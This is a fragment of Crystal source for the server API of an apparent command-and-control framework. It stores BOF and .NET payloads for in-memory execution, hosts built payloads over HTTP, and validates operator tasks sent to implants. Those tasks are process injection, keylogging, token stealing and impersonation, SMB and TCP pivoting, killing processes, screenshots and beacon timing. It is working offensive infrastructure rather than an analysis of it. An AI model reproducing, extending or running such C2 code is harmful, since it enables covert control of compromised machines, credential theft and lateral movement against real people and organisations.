      b.object do
        b.field "loader" { updated.not_nil!.to_json_with_body(b) }
      end
    end
  end

  def self.delete_loader(id : Int64?) : APIResult
    deleted = id ? store.delete_loader(id) : nil
    return api_error(404, "loader not found") unless deleted
    api_result { |b| b.object { b.field "ok", true } }
  end

  # The variables a template can reference, for the client editor's
  # on-demand variable sidebar (single source of truth: loaders.cr).
  def self.loader_template_variables : APIResult
    api_result do |b|
      b.object do
        b.field "variables" do
          b.array do
            LOADER_TEMPLATE_VARIABLES.each do |name, description|
              b.object do
                b.field "name", name
                b.field "description", description
              end
            end
          end
        end
      end
    end
  end

  # -------------------------------------------------------------------- bofs

  # Stored COFF object files (docs/protocol.md "BOFs"). The list carries
  # metadata only — raw bytes are fetched via /download and only ride
  # wire dispatch otherwise.

  # Stored-BOF cap. The implant's loader itself tolerates up to
  # IMPLANT_MAX_FILE (4 MiB), but objects this large are pathological for
  # an in-memory tool; keep uploads to 1 MiB.
  BOFS_MAX_BYTES = 1_i64 * 1024 * 1024

  # bof pack-format chars (docs/protocol.md "BOFs"): one per argv entry,
  # selecting the datap-blob field layout the implant packs (z = ANSI
  # string, Z = wide, i = int32, s = short, b = raw blob) - the same char
  # set stock CS bof_pack schemas use.
  BOF_FORMAT_CHARS = "zZisb"

  def self.list_bofs : APIResult
    api_result do |b|
      b.object do
        b.field "bofs" do
          b.array do
            store.list_bofs.each { |bof| bof.to_json(b) }
          end
        end
      end
    end
  end

  def self.upload_bof(body : JSON::Any) : APIResult
    name = body["name"]?.try &.as_s?
    if name.nil?
      return api_error(400, "name is required")
    end
    if (err = validate_bof_name(name))
      return api_error(400, err)
    end
    name = name.strip

    b64 = body["data_b64"]?.try &.as_s?
    return api_error(400, "data_b64 is required") if b64.nil?
    bytes =
      begin
        Base64.decode_string(b64).to_slice
      rescue Base64::Error | ArgumentError
        return api_error(400, "data_b64 is not valid base64")
      end
    return api_error(400, "object is empty") if bytes.empty?
    if bytes.bytesize.to_i64 > BOFS_MAX_BYTES
      return api_error(400,
        "object too large (#{bytes.bytesize} > #{BOFS_MAX_BYTES})")
    end

    bof =
      begin
        store.create_bof(name, bytes)
      rescue ex : SQLite3::Exception
        # Strict 409 on duplicate name (sha256 duplicates under a
        # DIFFERENT name are allowed on purpose); anything else is a
        # real error and propagates as a 500.
        raise ex unless ex.code == LibSQLite3::Code::CONSTRAINT.value
        return api_error(409, "bof name already exists")
      end
    api_result(201) do |b|
      b.object do
        b.field "bof" { bof.to_json(b) }
      end
    end
  end

  def self.get_bof(id : Int64?) : APIResult
    bof = id ? store.bof(id) : nil
    return api_error(404, "bof not found") unless bof

    api_result do |b|
      b.object do
        b.field "bof" { bof.to_json(b) }
      end
    end
  end

  # Parsed COFF surface for the client's BOF info dialog. Computed on read
  # from the stored bytes; a non-COFF upload still returns its row with
  # coff.valid=false rather than failing the request.
  def self.get_bof_info(id : Int64?) : APIResult
    bof = id ? store.bof(id) : nil
    return api_error(404, "bof not found") unless bof
    bytes = store.bof_bytes(bof.id)
    return api_error(404, "bof bytes not found") unless bytes

    api_result do |b|
      b.object do
        b.field "bof" { bof.to_json(b) }
        b.field "coff" { BofInfo.to_json(b, bytes) }
      end
    end
  end

  def self.delete_bof(id : Int64?) : APIResult
    deleted = id ? store.delete_bof(id) : nil
    return api_error(404, "bof not found") unless deleted
    api_result { |b| b.object { b.field "ok", true } }
  end

  # ----------------------------------------------------------------- dotnets

  # Stored .NET executables (docs/protocol.md "Dotnet"). Same surface as
  # the bofs endpoints minus the 1 MiB cap; the list carries metadata
  # only — raw bytes are fetched via /download and only ride wire
  # dispatch otherwise.

  def self.list_dotnets : APIResult
    api_result do |b|
      b.object do
        b.field "dotnets" do
          b.array do
            store.list_dotnets.each { |dotnet| dotnet.to_json(b) }
          end
        end
      end
    end
  end

  def self.upload_dotnet(body : JSON::Any) : APIResult
    name = body["name"]?.try &.as_s?
    if name.nil?
      return api_error(400, "name is required")
    end
    if (err = validate_dotnet_name(name))
      return api_error(400, err)
    end
    name = name.strip

    b64 = body["data_b64"]?.try &.as_s?
    return api_error(400, "data_b64 is required") if b64.nil?
    bytes =
      begin
        Base64.decode_string(b64).to_slice
      rescue Base64::Error | ArgumentError
        return api_error(400, "data_b64 is not valid base64")
      end
    return api_error(400, "file is empty") if bytes.empty?

    dotnet =
      begin
        store.create_dotnet(name, bytes)
      rescue ex : SQLite3::Exception
        # Strict 409 on the identity pair (name, .NET version); anything
        # else is a real error and propagates as a 500.
        raise ex unless ex.code == LibSQLite3::Code::CONSTRAINT.value
        return api_error(409, "dotnet name and .net version already exist")
      end
    api_result(201) do |b|
      b.object do
        b.field "dotnet" { dotnet.to_json(b) }
      end
    end
  end

  def self.get_dotnet(id : Int64?) : APIResult
    dotnet = id ? store.dotnet(id) : nil
    return api_error(404, "dotnet not found") unless dotnet

    api_result do |b|
      b.object do
        b.field "dotnet" { dotnet.to_json(b) }
      end
    end
  end

  # Parsed PE surface for the client's Dotnet info dialog. Computed on read
  # from the stored bytes; malformed/native images degrade to pe.valid=false
  # or an empty .NET block rather than failing the request.
  def self.get_dotnet_info(id : Int64?) : APIResult
    dotnet = id ? store.dotnet(id) : nil
    return api_error(404, "dotnet not found") unless dotnet
    bytes = store.dotnet_bytes(dotnet.id)
    return api_error(404, "dotnet bytes not found") unless bytes

    api_result do |b|
      b.object do
        b.field "dotnet" { dotnet.to_json(b) }
        b.field "pe" { DotnetInfo.to_json(b, bytes) }
      end
    end
  end

  def self.delete_dotnet(id : Int64?) : APIResult
    deleted = id ? store.delete_dotnet(id) : nil
    return api_error(404, "dotnet not found") unless deleted
    api_result { |b| b.object { b.field "ok", true } }
  end

  # ------------------------------------------------------------------ events

  def self.list_events(agent_id : String? = nil, limit : Int32 = 100) : APIResult
    limit = limit.clamp(1, MAX_LIST_LIMIT)
    events = store.list_events(agent_id: agent_id, limit: limit)
    api_result do |b|
      b.object do
        b.field "events" do
          b.array do
            events.each { |event| event.to_json(b) }
          end
        end
      end
    end
  end

  # ------------------------------------------------------------ users (settings)

  def self.list_users : APIResult
    api_result do |b|
      b.object do
        b.field "users" do
          b.array do
            # Key-free summaries: the create response is the only place a
            # user's API key is exposed (one-time-exposure contract).
            settings.users.each { |u| u.summary_json(b) }
          end
        end
      end
    end
  end

  # The create response is the only place a user's API key is ever exposed.
  def self.add_user(body : JSON::Any) : APIResult
    username = body["username"]?.try &.as_s?.try &.strip
    password = body["password"]?.try &.as_s?
    if username.nil? || username.empty? || password.nil? || password.empty?
      return api_error(400, "username and password are required")
    end
    begin
      user = settings.add_user(username, password)
    rescue ArgumentError
      # The create is serialized inside Settings (mutex over the
      # read-modify-write of the users section), so a concurrent create
      # that won the race surfaces here as a duplicate — not a lost
      # update and not a key named in the response that was never
      # persisted.
      return api_error(409, "user already exists")
    end
    api_result(201) do |b|
      b.object do
        b.field "username", user.username
        b.field "api_key", user.api_key
      end
    end
  end

  def self.delete_user(username : String) : APIResult
    return api_error(404, "unknown user") unless settings.remove_user(username)
    api_result { |b| b.object { b.field "ok", true } }
  end

  # ---------------------------------------------------------------- hosting

  # Payload hosting (docs/protocol.md "Payload hosting"): the second HTTP
  # surface that serves built payloads by id. The settings row persists
  # the on/off state and endpoint; the socket is bound/stopped here. The
  # token rides along (operator-authenticated endpoint, same as the users'
  # API keys), and listening/bind_error are the live socket state appended
  # through the block (same shape as listener_json).
  private def self.hosting_json(b, hosting : Settings::Hosting)
    hosting.to_json(b) do
      b.field "listening", payload_hosting.running?
      b.field "bind_error", payload_hosting.bind_error
    end
  end

  # The settings-row fallback: the config's hosting seeds (used when the
  # row has not been seeded yet — Halite.setup seeds it at startup).
  private def self.default_hosting : Settings::Hosting
    Settings::Hosting.new(enabled: false, bind: config.hosting_bind,
      port: config.hosting_port, path: config.hosting_path, token: config.hosting_token)
  end

  def self.get_hosting : APIResult
    hosting = settings.hosting || default_hosting
    api_result do |b|
      b.object do
        b.field "hosting" { hosting_json(b, hosting) }
      end
    end
  end

  # Applies the hosting settings (PATCH semantics: only the mentioned
  # fields are re-applied). The socket is re-bound when the kill switch
  # flips or the bind address/port move (path/token changes need no
  # rebind — the handler reads them per request). Bind failures are
  # recorded on the server object and surfaced through
  # listening/bind_error, never fatal (the row stays so the operator can
  # fix the endpoint and retry).
  def self.update_hosting(body : JSON::Any) : APIResult
    current = settings.hosting || default_hosting

    enabled = body["enabled"]?.try &.as_bool?

    bind = body["bind"]?.try &.as_s?
    if bind
      bind = bind.strip
      if bind.empty?
        return api_error(400, "bind must not be empty")
      end
    end

    port = body["port"]?.try &.as_i?.try &.to_i
    if port && (port <= 0 || port > 65535)
      return api_error(400, "port must be 1-65535")
    end

    path = body["path"]?.try &.as_s?
    if path
      path = Halite.normalize_hosting_path(path)
      if (err = validate_hosting_path(path))
        return api_error(400, err)
      end
    end

    token = body["token"]?.try &.as_s?

    # Resolve the effective kill switch BEFORE comparing: an unspecified
    # `enabled` keeps the current state, so a port-only PATCH rebinds
    # instead of falling into the toggle branch with a nil (falsy) value.
    target_enabled = enabled.nil? ? current.enabled : enabled.not_nil!

    updated = Settings::Hosting.new(
      enabled: target_enabled,
      bind: bind.nil? ? current.bind : bind.not_nil!,
      port: port || current.port,
      path: path || current.path,
      token: token.nil? ? current.token : token.not_nil!,
    )
    settings.save_hosting(updated)

    # Reconcile the socket: kill switch flipped, the bind address/port
    # moved while serving (rebind onto the new endpoint), or the kill
    # switch says "serve" but no socket is bound — a repeated PATCH with
    # the same settings retries a bind that failed earlier. Every
    # start/stop logs the endpoint it bound (or tried), same as startup.
    if target_enabled != current.enabled
      if target_enabled
        payload_hosting.start_and_log(updated)
      else
        payload_hosting.stop
        Log.info { "payload hosting stopped (was #{current.bind}:#{current.port})" }
      end
    elsif target_enabled && (!payload_hosting.running? || updated.port != current.port || updated.bind != current.bind)
      payload_hosting.start_and_log(updated)
    end

    hub.broadcast do |b|
      b.object do
        b.field "type", "hosting_updated"
        b.field "hosting" { hosting_json(b, updated) }
      end
    end
    api_result do |b|
      b.object do
        b.field "hosting" { hosting_json(b, updated) }
      end
    end
  end

  # ---------------------------------------------------------------- webhooks

  # Discord-style event POSTs (docs/protocol.md "Webhooks"). The webhooks
  # table is managed here and (as the authoritative source) by the
  # config file's webhooks: section; delivery itself runs on the
  # WebhookDispatcher fiber, never on these paths.

  def self.list_webhooks : APIResult
    api_result do |b|
      b.object do
        b.field "webhooks" do
          b.array do
            store.list_webhooks.each { |hook| hook.to_json(b) }
          end
        end
      end
    end
  end

  def self.create_webhook(body : JSON::Any) : APIResult
    name = body["name"]?.try &.as_s?
    if name.nil?
      return api_error(400, "name is required")
    end
    if (err = validate_webhook_name(name))
      return api_error(400, err)
    end
    name = name.strip

    url = body["url"]?.try &.as_s?
    if url.nil?
      return api_error(400, "url is required")
    end
    url = url.strip
    if (err = validate_webhook_url(url))
      return api_error(400, err)
    end

    events = body["events"]?.try &.as_s?
    if (err = validate_webhook_events(events))
      return api_error(400, err)
    end

    template = body["template"]?.try &.as_s?
    if (err = validate_webhook_template(template))
      return api_error(400, err)
    end

    # Absent / null / non-boolean all fall back to the default (true);
    # same leniency as the other endpoints' optional booleans.
    enabled = body["enabled"]?.try &.as_bool?
    enabled = true if enabled.nil?

    webhook =
      begin
        store.create_webhook(name, url, events: events, template: template,
          enabled: enabled)
      rescue ex : SQLite3::Exception
        # Strict 409 on duplicate name; anything else is a real error
        # and propagates as a 500.
        raise ex unless ex.code == LibSQLite3::Code::CONSTRAINT.value
        return api_error(409, "webhook name already exists")
      end
    api_result(201) do |b|
      b.object do
        b.field "webhook" { webhook.to_json(b) }
      end
    end
  end

  def self.update_webhook(id : Int64?, body : JSON::Any) : APIResult
    old = id ? store.webhook(id) : nil
    return api_error(404, "webhook not found") unless old

    name = body["name"]?.try &.as_s?
    if name
      name = name.strip
      if (err = validate_webhook_name(name))
        return api_error(400, err)
      end
    end

    url = body["url"]?.try &.as_s?
    if url
      url = url.strip
      if (err = validate_webhook_url(url))
        return api_error(400, err)
      end
    end

    events = body["events"]?.try &.as_s?
    if (err = validate_webhook_events(events))
      return api_error(400, err)
    end

    template = body["template"]?.try &.as_s?
    if (err = validate_webhook_template(template))
      return api_error(400, err)
    end

    enabled = body["enabled"]?.try &.as_bool?

    updated =
      begin
        store.update_webhook(old.id, name: name, url: url, events: events,
          template: template, enabled: enabled)
      rescue ex : SQLite3::Exception
        # Strict 409 on a duplicate name; anything else is a real error
        # and propagates as a 500.
        raise ex unless ex.code == LibSQLite3::Code::CONSTRAINT.value
        return api_error(409, "webhook name already exists")
      end
    return api_error(404, "webhook not found") unless updated

    api_result do |b|
      b.object do
        b.field "webhook" { updated.to_json(b) }
      end
    end
  end

  def self.delete_webhook(id : Int64?) : APIResult
    deleted = id ? store.delete_webhook(id) : nil
    return api_error(404, "webhook not found") unless deleted
    api_result { |b| b.object { b.field "ok", true } }
  end

  # Delivers one sample payload synchronously (ignores the enabled flag
  # and the events filter — an explicit operator request) and reports the
  # endpoint's answer: {"ok": bool, "status": int|null, "error": str|null}
  # (status null / ok false = the endpoint could not be reached).
  def self.test_webhook(id : Int64?) : APIResult
    webhook = id ? store.webhook(id) : nil
    return api_error(404, "webhook not found") unless webhook

    result = webhooks.deliver_sample(webhook)
    status = result[:status]
    ok = !status.nil? && (200..299).includes?(status.not_nil!)
    api_result do |b|
      b.object do
        b.field "ok", ok
        b.field "status", status
        b.field "error", result[:error]
      end
    end
  end

  # ------------------------------------------------------- task arg validation

  # Inject blob cap (mirrors the implant's IMPLANT_MAX_FILE).
  INJECT_MAX_BYTES = 4_i64 * 1024 * 1024

  # Token vault slot count (mirrors the implant's TOKEN_VAULT_SLOTS; docs/
  # protocol.md "Token vault"). Slots are 1-based: the slot/pid rides the
  # wire's TK_PID slot, where 0 means absent (the pid convention).
  TOKEN_VAULT_SLOTS = 16_i64

  # Validates `inject` task args (docs/protocol.md "Task types"): method +
  # pid are required, and the blob to inject comes from exactly ONE of
  #   - payload_id: that payload's built 'bin' artifact (read from the
  #     build dir at dispatch time, wire.cr task_record), or
  #   - data_b64: a blob file the client uploaded (same flow as `upload`).
  # Checking at creation gives the operator an immediate 400 instead of
  # a dispatched-then-failed task. Args are stored UNCHANGED: the client
  # matches task events by args, and a baked-in data_b64 would bloat
  # the DB row. Returns an error message, or nil when valid.
  private def self.validate_inject_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    method = h["method"]?.try &.as_s?
    unless method && INJECT_METHODS.includes?(method)
      return "inject method must be one of: #{INJECT_METHODS.join(", ")}"
    end
    pid = h["pid"]?.try &.as_i64?
    return "inject requires an integer 'pid'" unless pid && pid > 0
    return "inject 'pid' must fit a wire u32 (max #{TASK_ARG_MAX})" unless pid <= TASK_ARG_MAX

    has_id = !h["payload_id"]?.nil?
    has_b64 = !h["data_b64"]?.nil?
    if has_id == has_b64
      return "inject requires exactly one of payload_id or data_b64"
    end

    if has_id
      payload_id = h["payload_id"]?.try &.as_i64?
      return "payload_id must be an integer" unless payload_id
      payload = store.payload(payload_id)
      return "payload #{payload_id} not found" unless payload
      unless payload.status == "ready"
        return "payload #{payload_id} is not injectable (status: #{payload.status})"
      end
      unless payload.artifact == "bin"
        return "inject requires a 'bin' artifact " \
               "(payload #{payload_id} is '#{payload.artifact}')"
      end
      path = Builder.payload_file(payload.id, "bin")
      return "payload #{payload_id} artifact not found on disk" unless File.file?(path)
      size = File.size(path).to_i64
      if size > INJECT_MAX_BYTES
        return "payload #{payload_id} artifact too large " \
               "(#{size} > #{INJECT_MAX_BYTES})"
      end
    else
      b64 = h["data_b64"]?.try &.as_s?
      return "data_b64 must be a string" unless b64
      decoded =
        begin
          Base64.decode_string(b64).to_slice
        rescue Base64::Error | ArgumentError
          return "data_b64 is not valid base64"
        end
      if decoded.bytesize.to_i64 > INJECT_MAX_BYTES
        return "data_b64 too large (#{decoded.bytesize} > #{INJECT_MAX_BYTES})"
      end
    end

    nil
  end

  # Validates `keylog` task args (docs/protocol.md "Task types"): action
  # is required and one of start/stop/flush; interval (auto-flush period)
  # and max (buffer cap) are optional positive integers. Checking at
  # creation gives the operator an immediate 400 instead of a
  # dispatched-then-failed task. Args are stored UNCHANGED. Returns an
  # error message, or nil when valid.
  private def self.validate_keylog_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    action = h["action"]?.try &.as_s?
    unless action == "start" || action == "stop" || action == "flush"
      return "keylog action must be one of: start, stop, flush"
    end
    if (v = h["interval"]?)
      n = v.as_i64?
      return "keylog 'interval' must be a positive integer" unless n && n > 0
      return "keylog 'interval' must fit a wire u32 (max #{TASK_ARG_MAX})" unless n <= TASK_ARG_MAX
    end
    if (v = h["max"]?)
      n = v.as_i64?
      return "keylog 'max' must be a positive integer" unless n && n > 0
      return "keylog 'max' must fit a wire u32 (max #{TASK_ARG_MAX})" unless n <= TASK_ARG_MAX
    end

    nil
  end

  # Validates `bof` task args (docs/protocol.md "BOFs"): the COFF object
  # comes from exactly ONE of
  #   - bof_id: a stored object from the bofs table (its bytes are read at
  #     dispatch time, wire.cr task_record — same flow as inject), or
  #   - data_b64: an object file the client uploaded inline (same flow as
  #     inject's data_b64).
  # "args" (an optional string array) rides the argv list and is coerced
  # leniently at dispatch (put_arg_list), so it needs no check here.
  # "format" (optional) is the bof_pack schema - one char per arg - and
  # rides TK_PATH at dispatch; its length must match the args count.
  # Checking at creation gives the operator an immediate 400 instead of
  # a dispatched-then-failed task. Args are stored UNCHANGED: the client
  # matches task events by args. Returns an error message, or nil when
  # valid.
  private def self.validate_bof_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    has_id = !h["bof_id"]?.nil?
    has_b64 = !h["data_b64"]?.nil?
    if has_id == has_b64
      return "bof requires exactly one of bof_id or data_b64"
    end

    if has_id
      bof_id = h["bof_id"]?.try &.as_i64?
      return "bof_id must be an integer" unless bof_id
      return "bof #{bof_id} not found" unless store.bof(bof_id)
    else
      b64 = h["data_b64"]?.try &.as_s?
      return "data_b64 must be a string" unless b64
      decoded =
        begin
          Base64.decode_string(b64).to_slice
        rescue Base64::Error | ArgumentError
          return "data_b64 is not valid base64"
        end
      if decoded.bytesize.to_i64 > BOFS_MAX_BYTES
        return "data_b64 too large (#{decoded.bytesize} > #{BOFS_MAX_BYTES})"
      end
    end

    # The bof_pack schema: one char per argv entry (the client's `bof`
    # command builds it from i:/s:/Z:/b:/z: token prefixes). The implant
    # packs each argument per its char and fails a value that does not
    # parse; a length mismatch against the args count would mispack, so
    # reject it here (the implant re-checks at dispatch).
    if (fmt = h["format"]?)
      format = fmt.try &.as_s?
      return "format must be a string" unless format
      unless format.each_char.all? { |c| BOF_FORMAT_CHARS.includes?(c.to_s) }
        return "format chars must be one of #{BOF_FORMAT_CHARS} (got '#{format}')"
      end
      arg_count = h["args"]?.try &.as_a?.try(&.size) || 0
      unless format.bytesize == arg_count
        return "format length (#{format.bytesize}) must match the args count (#{arg_count})"
      end
    end

    nil
  end

  # Validates `dotnet` task args (docs/protocol.md "Dotnet"): the mode is a
  # REQUIRED "inline" | "subproc" string, and the .NET file comes from
  # exactly ONE of
  #   - dotnet_id: a stored file from the dotnets table (its bytes are read
  #     at dispatch time, wire.cr task_record — the bof precedent), or
  #   - data_b64: a file the client shipped inline (same flow as bof's).
  # No size cap: the stored/uploaded blob simply scales (the dotnets table
  # comment). "args" (an optional string array) rides the argv list and is
  # coerced leniently at dispatch (put_arg_list), so it needs no check here.
  # Checking at creation gives the operator an immediate 400 instead of a
  # dispatched-then-failed task. Args are stored UNCHANGED. Returns an error
  # message, or nil when valid.
  private def self.validate_dotnet_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    mode = h["mode"]?.try &.as_s?
    return "dotnet requires a mode (inline or subproc)" if mode.nil?
    unless Halite::DOTNET_MODES.includes?(mode)
      return "dotnet mode must be inline or subproc (got '#{mode}')"
    end

    has_id = !h["dotnet_id"]?.nil?
    has_b64 = !h["data_b64"]?.nil?
    if has_id == has_b64
      return "dotnet requires exactly one of dotnet_id or data_b64"
    end

    if has_id
      dotnet_id = h["dotnet_id"]?.try &.as_i64?
      return "dotnet_id must be an integer" unless dotnet_id
      return "dotnet #{dotnet_id} not found" unless store.dotnet(dotnet_id)
    else
      b64 = h["data_b64"]?.try &.as_s?
      return "data_b64 must be a string" unless b64
      # Validate the decode at creation (the bof precedent): a numeric
      # or malformed data_b64 would otherwise 201 and silently lose
      # TK_DATA at dispatch. No SIZE cap (the stored/uploaded blob
      # scales; the REST body cap bounds the aggregate).
      begin
        Base64.decode_string(b64)
      rescue Base64::Error | ArgumentError
        return "data_b64 is not valid base64"
      end
    end

    nil
  end

  # Validates `token` task args (docs/protocol.md "Token vault"): action is
  # required and one of steal/impersonate/restore/list; steal takes an
  # optional positive pid (absent = the implant's own token) and an
  # optional label string; impersonate requires a 1-based slot within the
  # vault. Checking at creation gives the operator an immediate 400 instead
  # of a dispatched-then-failed task. Args are stored UNCHANGED. Returns an
  # error message, or nil when valid.
  private def self.validate_token_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    action = h["action"]?.try &.as_s?
    unless action == "steal" || action == "impersonate" ||
           action == "restore" || action == "list"
      return "token action must be one of: steal, impersonate, restore, list"
    end
    if action == "steal"
      if (v = h["pid"]?)
        n = v.as_i64?
        return "token steal 'pid' must be a positive integer" unless n && n > 0
        return "token steal 'pid' must fit a wire u32 (max #{TASK_ARG_MAX})" unless n <= TASK_ARG_MAX
      end
      if (v = h["label"]?)
        return "token steal 'label' must be a string" unless v.as_s?
      end
    elsif action == "impersonate"
      n = h["slot"]?.try &.as_i64?
      unless n && n >= 1 && n <= TOKEN_VAULT_SLOTS
        return "token impersonate requires a 'slot' (1-#{TOKEN_VAULT_SLOTS})"
      end
    end

    nil
  end

  # Validates `pivot` task args. TCP retains the original port/bind shape;
  # SMB selects a named-pipe listener and optionally grants Everyone access.
  # The absent type is treated as TCP for compatibility with already queued
  # tasks. Args are stored UNCHANGED; wire.cr maps the selected type to the
  # existing task slots and per-task flag bits.
  private def self.validate_pivot_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    type = h["type"]?.try &.as_s?
    if (raw_type = h["type"]?) && !raw_type.raw.nil? && type.nil?
      return "pivot 'type' must be tcp or smb"
    end
    type ||= h["pipe"]?.try(&.as_s?) ? "smb" : "tcp"
    unless {"tcp", "smb"}.includes?(type)
      return "pivot 'type' must be tcp or smb"
    end

    if type == "smb"
      pipe = h["pipe"]?.try &.as_s?
      return "pivot smb requires a 'pipe' path" unless pipe
      unless SMB.valid_pipe_path?(pipe)
        return "pivot 'pipe' must be \\\\.\\pipe\\name or \\\\host\\pipe\\name"
      end
      if (value = h["allow_all"]?)
        return "pivot 'allow_all' must be a boolean" unless value.raw.is_a?(Bool)
      end
      return nil
    end

    port = h["port"]?
    n : Int64? = nil
    if port && port.raw.is_a?(Number)
      n = port.as_i64?
    end
    return "pivot requires a 'port' (1-65535)" unless n && n >= 1 && n <= 65535

    if (v = h["bind"]?)
      s = v.as_s?
      return "pivot 'bind' must be a string" unless s
      unless s.matches?(/^[A-Za-z0-9._-]+$/)
        return "pivot 'bind' may only contain letters, digits, dot, dash, underscore"
      end
    end

    nil
  end

  # Validates `killproc` task args: pid is required and positive. Checking
  # at creation gives the operator an immediate 400 instead of a
  # dispatched-then-failed task. Returns an error message, or nil when
  # valid.
  private def self.validate_killproc_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    pid = h["pid"]?.try &.as_i64?
    return "killproc requires an integer 'pid'" unless pid && pid > 0
    return "killproc 'pid' must fit a wire u32 (max #{TASK_ARG_MAX})" unless pid <= TASK_ARG_MAX

    nil
  end

  # Wire u32 ceiling for task numeric args. The dispatch conversions WRAP
  # past it (Crystal's `to_u32!` wraps, it does not raise — wire.cr's
  # arg_u32 clamps defensively), so every numeric field is range-checked
  # at creation: an unchecked -1 would dispatch as 4294967295 and change
  # the implant's behavior instead of failing with a 400 here.
  TASK_ARG_MAX = UInt32::MAX.to_i64

  # One OPTIONAL numeric task arg: integer-typed and within [min, max]
  # when present. Returns an error message, or nil when valid. NB:
  # as_i64? — NOT as_i? — because as_i? raises OverflowError on values
  # above Int32 instead of returning nil (a 500 instead of a 400).
  private def self.check_numeric_arg(h : Hash(String, JSON::Any), key : String,
                                     min : Int64, max : Int64,
                                     label : String) : String?
    return nil unless (v = h[key]?)
    n = v.as_i64? || return "'#{label}' must be an integer"
    return nil if min <= n <= max
    "'#{label}' must be between #{min} and #{max}"
  end

  # Validates `sleep` task args (docs/protocol.md "Task types"): the
  # beacon interval and jitter. Both are optional (absent = the implant's
  # current values), but when present they ride wire u32 slots and must
  # stay in the ranges the result-ingestion path clamps to (1-86400 /
  # 0-100) — a wrapped -1 would stall or tight-loop the beacon.
  private def self.validate_sleep_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    if (err = check_numeric_arg(h, "seconds", 1_i64, 86_400_i64, "seconds"))
      return err
    end
    check_numeric_arg(h, "jitter", 0_i64, 100_i64, "jitter")
  end

  # Validates `screenshot` task args: the JPEG quality rides a wire u32
  # slot (the implant clamps 1-100 itself; a wrapped value would change
  # meaning instead of failing here).
  private def self.validate_screenshot_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    check_numeric_arg(h, "quality", 1_i64, 100_i64, "quality")
  end

  # Validates `spawnas` task args: the target pid is optional (absent =
  # the implant's default) but when present rides the wire u32 pid slot.
  private def self.validate_spawnas_args(args : JSON::Any) : String?
    h = args.as_h?
    return "args must be a JSON object" unless h

    check_numeric_arg(h, "pid", 1_i64, TASK_ARG_MAX, "pid")
  end

  # Dispatches the per-type arg validation (the validate_*_args helpers
  # above). Shared by the task and loop creation operations: a TimeLoop's
  # inner task is validated exactly like a direct task, so
  # `timeloop 12 300 keylog` (missing action) fails with a 400 at
  # creation instead of every iteration failing on the implant. Types
  # without extra rules (shell, ps, ...) validate nothing here.
  private def self.validate_task_args(type : String, args : JSON::Any) : String?
    case type
    when "inject"
      # method/pid/source: the blob itself is resolved at dispatch time
      # (wire.cr task_record), args are stored unchanged.
      validate_inject_args(args)
    when "killproc"
      validate_killproc_args(args)
    when "keylog"
      # action/interval/max.
      validate_keylog_args(args)
    when "pivot"
      # port/bind.
      validate_pivot_args(args)
    when "bof"
      # exactly one of bof_id/data_b64, row exists, size cap; the object
      # bytes are resolved at dispatch time.
      validate_bof_args(args)
    when "dotnet"
      # mode required, exactly one of dotnet_id/data_b64 (string + valid
      # base64), row exists; the file bytes are resolved at dispatch
      # time, no size cap (docs/protocol.md "Dotnet").
      validate_dotnet_args(args)
    when "token"
      # action/pid/slot/label (docs/protocol.md "Token vault").
      validate_token_args(args)
    when "sleep"
      # seconds/jitter ranges (wire u32 slots; the result path clamps
      # the same ranges).
      validate_sleep_args(args)
    when "screenshot"
      # quality range (wire u32 slot).
      validate_screenshot_args(args)
    when "spawnas"
      # pid range (wire u32 slot).
      validate_spawnas_args(args)
    else
      nil
    end
  end
end